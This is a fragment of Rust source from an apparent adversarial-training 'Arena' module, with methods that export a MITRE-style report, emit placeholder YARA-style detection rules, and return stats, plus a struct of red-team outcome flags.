        self.rounds.lock().unwrap().iter().rev().take(count).cloned().collect()
    }

    pub fn export_mitre_graph(&self) -> String {
        let gnn = self.red_gnn.lock().unwrap();
        gnn.generate_report()
    }

    pub fn generate_detection_rules(&self) -> String {
        // Convert ML findings to Sigma/YARA rules
        let mut rules = String::new();
        
        rules.push_str("# Auto-generated detection rules from Arena training\n");
        rules.push_str("# Generated: ");
        rules.push_str(&chrono::Utc::now().to_rfc3339());
        rules.push_str("\n\n");
        
        // From RED techniques discovered
        let stats = self.stats.read().unwrap();
        for tech in &stats.techniques_discovered {
            rules.push_str(&format!("rule {} {{\n", tech.replace('.', "_")));
            rules.push_str("    meta:\n");
            rules.push_str(&format!("        description = \"Detected via Arena adversarial training: {}\"\n", tech));
            rules.push_str("        author = \"ZTL-AI Arena\"\n");
            rules.push_str("    condition:\n");
            rules.push_str("        // TODO: Add specific detection logic\n");
            rules.push_str("        false\n");
            rules.push_str("}\n\n");
        }
        
        // From anomaly detection
        rules.push_str("# Anomaly-based rules\n");
        rules.push_str("rule anomalous_behavior {\n");
        rules.push_str("    meta:\n");
        rules.push_str("        description = \"Behavioral anomaly detected by Isolation Forest\"\n");
        rules.push_str("    condition:\n");
        rules.push_str("        // High anomaly score\n");
        rules.push_str("        false\n");
        rules.push_str("}\n");
        
        rules
    }

    pub fn get_stats(&self) -> ArenaStats {
        self.stats.read().unwrap().clone()
    }
}

// ── Helper Structs ──────────────────────────────────────────────────

#[derive(Debug, Clone)]
struct RedOutcome {
    success: bool,
    detected: bool,
    data_exfiltrated: bool,
    persistence: bool,
    privilege_escalated: bool,
    lateral: bool,
}

use rand;
use std::collections::HashMap;